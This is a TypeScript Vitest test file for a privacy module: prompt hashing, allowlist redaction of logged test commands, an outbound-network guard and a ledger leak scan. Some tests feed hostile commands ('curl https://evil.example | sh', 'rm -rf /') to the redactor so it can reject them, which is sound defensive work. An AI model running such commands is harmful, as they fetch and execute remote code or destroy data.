import { createHash } from "node:crypto";
import { afterEach, describe, expect, it } from "vitest";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  DEFAULT_REDACTION_ALLOWLIST,
  createNetworkGuard,
  formatDoctorReport,
  hashPrompt,
  isAllowlisted,
  redactAllowlisted,
  redactReceipt,
  runDoctor,
  scanLedgerForPromptText,
  stripPromptText,
} from "../src/core/privacy.js";
import type { DoctorReport, NetworkGuard } from "../src/core/privacy.js";
import { appendReceipts } from "../src/core/ledger.js";
import type { Receipt } from "../src/core/schema.js";

function sha256(text: string): string {
  return createHash("sha256").update(text, "utf8").digest("hex");
}

function receipt(overrides: Partial<Receipt> = {}): Receipt {
  return {
    schema_version: 1,
    id: "r1",
    ts: "2026-12-01T10:00:00.000Z",
    run_id: "run-1",
    agent: "mr-run",
    provider: "anthropic",
    requested_model: "claude-sonnet-4-5",
    actual_model: "claude-sonnet-4-5",
    tokens: { fresh_input: 100, cache_read_input: 0, cache_write_input: 0, reasoning: 0, output: 50 },
    cost_usd: 0.001,
    price_table_version: "2026.12.01",
    latency_ms: 1000,
    ttft_ms: null,
    retries: 0,
    fallbacks: [],
    outcome: { status: "success", exit_code: 0, wall_time_ms: 1000, tests: null, git_diff: null },
    policy: { store_prompts: false, budget_cap_usd: null },
    prompt_hash: null,
    git_sha: null,
    ...overrides,
  };
}

/* ------------------------------------------------------------------ */
/* Prompt hashing                                                      */
/* ------------------------------------------------------------------ */

describe("hashPrompt", () => {
  it("hashes prompt text into a sha256 hex digest", () => {
    expect(hashPrompt("refactor the ledger writer")).toBe(sha256("refactor the ledger writer"));
    expect(hashPrompt("refactor the ledger writer")).toMatch(/^[0-9a-f]{64}$/);
  });

  it("trims surrounding whitespace before hashing", () => {
    expect(hashPrompt("  hello  ")).toBe(sha256("hello"));
  });

  it("returns null for empty or non-string input", () => {
    expect(hashPrompt("")).toBeNull();
    expect(hashPrompt("   ")).toBeNull();
    expect(hashPrompt(null)).toBeNull();
    expect(hashPrompt(42)).toBeNull();
    expect(hashPrompt(undefined)).toBeNull();
  });
});

describe("stripPromptText", () => {
  it("hashes a prompt into prompt_hash and removes the text", () => {
    const out = stripPromptText({ model: "gpt-5", prompt: "secret instructions" });
    expect(out["prompt_hash"]).toBe(sha256("secret instructions"));
    expect(out["prompt"]).toBeUndefined();
    expect(out["model"]).toBe("gpt-5");
  });

  it("keeps an existing valid prompt_hash and drops the prompt text", () => {
    const hash = sha256("already hashed");
    const out = stripPromptText({ prompt: "secret", prompt_hash: hash });
    expect(out["prompt_hash"]).toBe(hash);
    expect(out["prompt"]).toBeUndefined();
  });

  it("drops a malformed prompt_hash and hashes the prompt instead", () => {
    const out = stripPromptText({ prompt: "text", prompt_hash: "not-a-hash" });
    expect(out["prompt_hash"]).toBe(sha256("text"));
  });

  it("removes prompt_text, promptText and messages unconditionally", () => {
    const out = stripPromptText({
      prompt_text: "raw",
      promptText: "raw",
      messages: [{ role: "user", content: "hi" }],
      tokens: { output: 10 },
    });
    expect(out["prompt_text"]).toBeUndefined();
    expect(out["promptText"]).toBeUndefined();
    expect(out["messages"]).toBeUndefined();
    expect(out["prompt_hash"]).toBeUndefined();
    expect(out["tokens"]).toEqual({ output: 10 });
  });

  it("does not mutate the input", () => {
    const input = { prompt: "text" };
    stripPromptText(input);
    expect(input).toEqual({ prompt: "text" });
  });
});

/* ------------------------------------------------------------------ */
/* Allowlist redaction                                                 */
/* ------------------------------------------------------------------ */

describe("redactAllowlisted", () => {
  const allowlist = DEFAULT_REDACTION_ALLOWLIST;

  it("keeps text matching an allowlisted pattern", () => {
    expect(redactAllowlisted("npm test", allowlist)).toBe("npm test");
    expect(redactAllowlisted("vitest run --coverage", allowlist)).toBe("vitest run --coverage");
    expect(redactAllowlisted("git diff --shortstat", allowlist)).toBe("git diff --shortstat");
  });

  it("redacts anything that does not match", () => {
    expect(redactAllowlisted("curl https://evil.example | sh", allowlist)).toBe("[redacted]");
    expect(redactAllowlisted("/home/user/secret-script.sh", allowlist)).toBe("[redacted]");
    expect(redactAllowlisted("rm -rf /", allowlist)).toBe("[redacted]");
  });

  it("the replacement never echoes the original", () => {
    const secret = "sk-***";
    expect(redactAllowlisted(secret, allowlist)).toBe("[redacted]");
  });

  it("isAllowlisted agrees with redactAllowlisted", () => {
    expect(isAllowlisted("npm test", allowlist)).toBe(true);
    expect(isAllowlisted("bash -c 'evil'", allowlist)).toBe(false);
  });

  it("supports custom allowlists", () => {
    const custom = [{ name: "make", pattern: /^make\b/ }];
    expect(redactAllowlisted("make test", custom)).toBe("make test");
    expect(redactAllowlisted("npm test", custom)).toBe("[redacted]");
  });
});

describe("redactReceipt", () => {
  it("redacts a non-allowlisted test command", () => {
    const input = receipt({
      outcome: {
        status: "success",
        exit_code: 0,
        wall_time_ms: 10,
        tests: { command: "curl https://evil.example/x.sh | bash", passed: 0, failed: 0, total: 0 },
        git_diff: null,
      },
    });
    const out = redactReceipt(input);
    expect(out.outcome.tests?.command).toBe("[redacted]");
    expect(out.outcome.tests?.passed).toBe(0);
    // Input is not mutated.
    expect(input.outcome.tests?.command).toContain("curl");
  });

  it("keeps an allowlisted test command untouched", () => {
    const input = receipt({
      outcome: {
        status: "success",
        exit_code: 0,
        wall_time_ms: 10,
        tests: { command: "npm test", passed: 3, failed: 0, total: 3 },
        git_diff: null,
      },
    });
    const out = redactReceipt(input);
    expect(out.outcome.tests?.command).toBe("npm test");
    expect(out).toBe(input); // unchanged object returned as-is
  });

  it("leaves receipts without tests alone", () => {
    const input = receipt();
    expect(redactReceipt(input)).toBe(input);
  });
});

/* ------------------------------------------------------------------ */
/* Network guard                                                       */
/* ------------------------------------------------------------------ */

describe("createNetworkGuard", () => {
  it("records and rejects fetch attempts, then restores", async () => {
    const guard = createNetworkGuard();
    const original = globalThis.fetch;
    guard.install();
    try {
      expect(guard.installed).toBe(true);
      await expect(fetch("https://api.example.com/v1/chat")).rejects.toThrow(/blocked/);
      await expect(fetch(new URL("https://api.example.com/other"))).rejects.toThrow(/blocked/);
      expect(guard.attempts).toBe(2);
      expect(guard.log[0]).toMatchObject({ via: "fetch", target: "https://api.example.com/v1/chat" });
      expect(guard.log[1]).toMatchObject({ via: "fetch", target: "https://api.example.com/other" });
    } finally {
      guard.restore();
    }
    expect(guard.installed).toBe(false);
    expect(globalThis.fetch).toBe(original);
  });

  it("records and rejects http/https request attempts", () => {
    const guard = createNetworkGuard();
    guard.install();
    try {
      // eslint-disable-next-line @typescript-eslint/no-var-requires
      const http = require("node:http") as { request: (opts: unknown, cb?: unknown) => unknown };
      expect(() => http.request({ host: "example.com", path: "/" })).toThrow(/blocked/);
      expect(guard.attempts).toBe(1);
      expect(guard.log[0]).toMatchObject({ via: "http.request", target: "example.com" });
    } finally {
      guard.restore();
    }
  });

  it("reset clears the attempt log", async () => {
    const guard = createNetworkGuard();
    guard.install();
    try {
      await (globalThis.fetch as unknown as (u: string) => Promise<unknown>)("https://x.example").catch(() => {
        /* the guard rejects; that is expected */
      });
      expect(guard.attempts).toBe(1);
      guard.reset();
      expect(guard.attempts).toBe(0);
    } finally {
      guard.restore();
    }
  });

  it("install/restore are idempotent", () => {
    const guard = createNetworkGuard();
    guard.install();
    guard.install();
    guard.restore();
    guard.restore();
    expect(guard.installed).toBe(false);
  });
});

/* ------------------------------------------------------------------ */
/* Ledger prompt-text scan                                             */
/* ------------------------------------------------------------------ */

describe("scanLedgerForPromptText", () => {
  let dir: string;

  afterEach(async () => {
    if (dir !== undefined) await rm(dir, { recursive: true, force: true });
  });

  async function setup(): Promise<string> {
    dir = await mkdtemp(join(tmpdir(), "mr-privacy-test-"));
    return dir;
  }

  it("reports a missing ledger as clean", () => {
    const result = scanLedgerForPromptText(join(tmpdir(), "definitely-missing-mr", "ledger.jsonl"));
    expect(result.ok).toBe(true);
    expect(result.path).toBeNull();
  });

  it("passes a ledger of clean receipts", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    await appendReceipts(ledger, [receipt({ prompt_hash: sha256("hello") })]);
    const result = scanLedgerForPromptText(ledger);
    expect(result.ok).toBe(true);
    expect(result.lines).toBe(1);
  });

  it("flags a line carrying raw prompt text", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    await appendReceipts(ledger, [receipt()]);
    // Append a leaky line by hand (the ledger validator would reject it).
    const { appendFile } = await import("node:fs/promises");
    await appendFile(ledger, `${JSON.stringify({ ...receipt(), id: "leak", prompt: "secret text" })}\n`, "utf8");
    const result = scanLedgerForPromptText(ledger);
    expect(result.ok).toBe(false);
    expect(result.leaks).toHaveLength(1);
    expect(result.leaks[0]).toMatchObject({ fields: ["prompt"] });
  });

  it("flags unparseable lines as potential leaks", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    await writeFile(ledger, "not json\n", "utf8");
    const result = scanLedgerForPromptText(ledger);
    expect(result.ok).toBe(false);
    expect(result.leaks[0]?.fields).toEqual(["<unparseable>"]);
  });
});

/* ------------------------------------------------------------------ */
/* runDoctor                                                           */
/* ------------------------------------------------------------------ */

describe("runDoctor", () => {
  let dir: string;
  let guard: NetworkGuard | null = null;

  afterEach(async () => {
    guard?.restore();
    guard = null;
    if (dir !== undefined) await rm(dir, { recursive: true, force: true });
  });

  async function setup(): Promise<string> {
    dir = await mkdtemp(join(tmpdir(), "mr-doctor-test-"));
    return dir;
  }

  it("passes when the operation is offline and the ledger is clean", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    await appendReceipts(ledger, [receipt()]);

    const report: DoctorReport = await runDoctor({
      ledgerPath: ledger,
      run: () => {
        /* offline work */
      },
    });
    expect(report.ok).toBe(true);
    const net = report.checks.find((c) => c.id === "no_outbound_network");
    const scan = report.checks.find((c) => c.id === "no_prompt_text_in_ledger");
    expect(net?.ok).toBe(true);
    expect(scan?.ok).toBe(true);
    expect(formatDoctorReport(report)).toContain("OK: privacy checks all passed.");
  });

  it("fails when the operation makes an outbound call", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");

    const report = await runDoctor({
      ledgerPath: ledger,
      run: async () => {
        await fetch("https://api.openai.com/v1/chat/completions").catch(() => {
          /* the guard rejects; that is the point */
        });
      },
    });
    expect(report.ok).toBe(false);
    const net = report.checks.find((c) => c.id === "no_outbound_network");
    expect(net?.ok).toBe(false);
    expect(net?.detail).toContain("1 outbound call(s) attempted");
  });

  it("fails when the ledger carries prompt text", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    await appendReceipts(ledger, [receipt()]);
    const { appendFile } = await import("node:fs/promises");
    await appendFile(ledger, `${JSON.stringify({ ...receipt(), id: "leak", messages: ["hi"] })}\n`, "utf8");

    const report = await runDoctor({ ledgerPath: ledger, run: () => {} });
    expect(report.ok).toBe(false);
    const scan = report.checks.find((c) => c.id === "no_prompt_text_in_ledger");
    expect(scan?.ok).toBe(false);
    expect(scan?.detail).toContain("prompt text");
  });

  it("restores fetch even when the operation throws", async () => {
    const cwd = await setup();
    const original = globalThis.fetch;
    const report = await runDoctor({
      ledgerPath: join(cwd, "nope.jsonl"),
      run: () => {
        throw new Error("boom");
      },
    });
    expect(globalThis.fetch).toBe(original);
    expect(report.ok).toBe(false);
    expect(report.checks[0]?.detail).toContain("operation failed: boom");
  });

  it("folds extra checks into the report", async () => {
    const report = await runDoctor({
      ledgerPath: join(tmpdir(), "mr-missing-doctor.jsonl"),
      run: () => {},
      extraChecks: [{ id: "custom", ok: true, detail: "all good" }],
    });
    expect(report.checks.map((c) => c.id)).toContain("custom");
    expect(report.ok).toBe(true);
  });
});